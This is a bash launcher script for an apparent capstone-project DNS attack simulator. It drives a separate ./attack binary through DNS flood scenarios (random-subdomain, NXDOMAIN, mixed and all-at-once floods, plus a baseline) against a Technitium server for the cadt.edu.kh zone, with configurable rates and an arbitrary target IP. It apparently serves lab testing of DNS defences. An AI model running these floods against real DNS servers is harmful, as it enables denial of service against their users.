#!/usr/bin/env bash
# Ready-to-run launcher for the Capstone DNS attack simulator.
# Run this from the Linux VM (VMware) that can reach the Technitium DNS server on UDP/53.
#
#   Usage:  ./run-attack.sh <DNS_SERVER_IP> [scenario]
#
#   scenarios:
#     subdomains   random-subdomain flood  (DGA-style <label>.cadt.edu.kh)   [default]
#     nxdomain     NXDOMAIN flood          (guaranteed non-existent names)
#     mixed        random subdomains + random types + random source ports
#     all          every attack mode at once (loud)
#     baseline     benign-looking queries against the real zone records
#
set -euo pipefail
cd "$(dirname "$0")"

DNS_SERVER="${1:-}"
SCENARIO="${2:-subdomains}"
PORT="${PORT:-5353}"            # Technitium Docker publishes DNS on host 5353; override: PORT=53 ./run-attack.sh ...
DOMAIN="cadt.edu.kh"            # the live Technitium zone
SUBS="wordlists/subdomains.txt"
NX="wordlists/nxdomains.txt"

if [[ -z "$DNS_SERVER" ]]; then
  echo "Usage: $0 <DNS_SERVER_IP> [subdomains|nxdomain|mixed|all|baseline]"
  echo "  DNS_SERVER_IP = the IP of the machine running Technitium (its DNS)"
  echo "  PORT env var  = DNS port (default 5353 for local Technitium Docker)"
  exit 1
fi

[[ -x ./attack ]] || { echo "[*] building..."; make; }

echo "[*] Target DNS : $DNS_SERVER:$PORT"
echo "[*] Zone       : $DOMAIN"
echo "[*] Scenario   : $SCENARIO"
echo

case "$SCENARIO" in
  subdomains)
    ./attack "$DNS_SERVER" "$DOMAIN" -p "$PORT" -t 4 -r 500 -d 30 \
        --random-subdomains -w "$SUBS" ;;
  nxdomain)
    ./attack "$DNS_SERVER" "$DOMAIN" -p "$PORT" -t 4 -r 500 -d 30 \
        --nxdomain-flood -W "$NX" ;;
  mixed)
    ./attack "$DNS_SERVER" "$DOMAIN" -p "$PORT" -t 6 -r 1000 -d 60 \
        --random-subdomains -w "$SUBS" --random-types --random-ports ;;
  all)
    ./attack "$DNS_SERVER" "$DOMAIN" -p "$PORT" -t 8 -r 2000 -d 60 \
        --all-attacks -w "$SUBS" -W "$NX" ;;
  baseline)
    ./attack "$DNS_SERVER" "$DOMAIN" -p "$PORT" -t 2 -r 100 -d 30 ;;
  *)
    echo "unknown scenario: $SCENARIO"; exit 1 ;;
esac
